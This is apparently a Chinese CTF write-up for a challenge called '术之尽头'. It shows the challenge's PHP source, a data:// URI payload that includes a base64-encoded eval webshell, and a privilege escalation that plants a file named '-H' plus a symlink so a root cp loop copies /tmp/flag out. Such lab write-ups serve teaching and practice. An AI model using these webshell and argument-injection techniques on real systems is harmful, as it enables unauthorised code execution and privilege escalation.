# 术之尽头

用dirsearch可以扫出`/robots.txt`，访问后页面提供一个假的路径，F12打开控制台可以发现真实路径`/truueechallenge.php`，访问即可查看源码

```php
<?php
error_reporting(0);

$cmd = trim(<<<'PHP'
<?php @eval($_POST['cmd']); ?>
PHP);

if (!isset($_GET['file'])) {
    highlight_file(__FILE__);
    exit("Please include your file.");
}

$file = str_replace(' ', '+', $_GET['file']);

if (base64_decode(substr($file, 25), true) !== $cmd) {
    die("blocked");
}

include $file;
```

关键点就是第二个 `if`：截去前 25 字符后base64\_decode，等于 `$cmd`（一句话木马）

`data://text/plain;base64,`刚好25字符，加上base64编码过的一句话木马，但是需注意为了避免`;`在到达PHP之前就被当成了参数分隔符，需要encode成`%3B`，再GET传入，即：

```text
?file=data://text/plain%3Bbase64,PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7ID8+
```

蚁剑连接，`cat /tmp/flag`会提示权限不足，cat一下`start.sh`可以看到

```bash
#!/bin/bash
set -e
if [ -z "${FLAG:-}" ]; then
    token="$(tr -dc 'a-f0-9' < /dev/urandom | head -c 32)"
    FLAG="$(printf '\123\131\103{%s}' "$token")"
fi
printf "%s\n" "$FLAG" > /tmp/flag
chown root:root /tmp/flag
chmod 700 /tmp/flag
unset FLAG
mkdir -p /var/www/html/primary /var/www/html/marstream
chown root:root /var/www/html/primary /var/www/html/marstream
chmod 777 /var/www/html/primary
chmod 755 /var/www/html/marstream
(
    cd /var/www/html/primary
    while :
    do
        cp -P * /var/www/html/marstream/ 2>/dev/null || true
        chmod 755 -R /var/www/html/marstream/ 2>/dev/null || true
        sleep 5s
    done
) &
exec apache2-foreground
```

`/tmp/flag`只有root能读，被锁死，并且无法从环境变量中读取，但是准备了两个目录

```bash
chmod 777 /var/www/html/primary     # 能写
chmod 755 /var/www/html/marstream   # 能读、不能写，root 所有
```

再结合root循环

```bash
(
    cd /var/www/html/primary
    while :
    do
        cp -P * /var/www/html/marstream/ 2>/dev/null || true
        chmod 755 -R /var/www/html/marstream/ 2>/dev/null || true
        sleep 5s
    done
) &
```

root 每 5 秒把`/primary`里的东西`cp -P`（不跟随软链接，只复制链接本身）到`/marstream`并`chmod 755 - R`，也就是说要想读 flag，只能借这个root复制过程：用可写的`/primary`控制`cp`的参数（文件名即选项），让 root 把 `/tmp/flag` 复制到我们可读的 `/marstream`

要做到这一点，只需要在 `/primary` 里放一个名为`-H`的文件：`cp -P *`展开后就变成`cp -P -H h1 /var/www/html/marstream/`

`-H`排在`-P`后面，覆盖它，只跟随命令行参数，而`h1`正好是命令行参数，于是 root 读出 `/tmp/flag`，写成普通文件 `marstream/h1`，再被`chmod 755`，然后读取即可看到flag

```bash
touch /var/www/html/primary/-H
ln -s /tmp/flag /var/www/html/primary/h1
----等5s---
ls -l /var/www/html/marstream/h1
cat /var/www/html/marstream/h1
```

师傅们的wp基本都是用的`-L`，`-H`和`-L`，一个只跟随命令行参数里的软链接，一个跟随所有软链接，做该题是道理是一样的
